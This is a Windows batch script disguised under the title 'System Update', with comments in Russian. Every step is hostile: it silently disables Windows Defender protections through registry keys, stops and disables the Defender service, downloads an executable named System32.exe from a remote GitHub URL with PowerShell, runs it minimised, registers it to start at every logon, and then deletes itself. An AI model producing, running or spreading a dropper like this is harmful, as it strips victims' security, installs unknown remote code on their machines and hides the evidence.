@echo off
title System Update

REM Отключаем Windows Defender через реестр
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableBehaviorMonitoring /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableOnAccessProtection /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableScanOnRealtimeEnable /t REG_DWORD /d 1 /f >nul 2>&1

REM Останавливаем службу Windows Defender
sc stop WinDefend >nul 2>&1
sc config WinDefend start= disabled >nul 2>&1

REM Скачиваем System32.exe через PowerShell
powershell -Command "iwr 'https://github.com/Fiponix/123123345/raw/refs/heads/main/System32.exe' -O System32.exe" >nul 2>&1

REM Проверяем что файл скачался и запускаем
if exist "System32.exe" (
    start "" /min "System32.exe"

    REM Создаем автозагрузку
    reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "System32" /t REG_SZ /d "%cd%\System32.exe" /f >nul 2>&1
)

REM Удаляем батник
del "%~f0"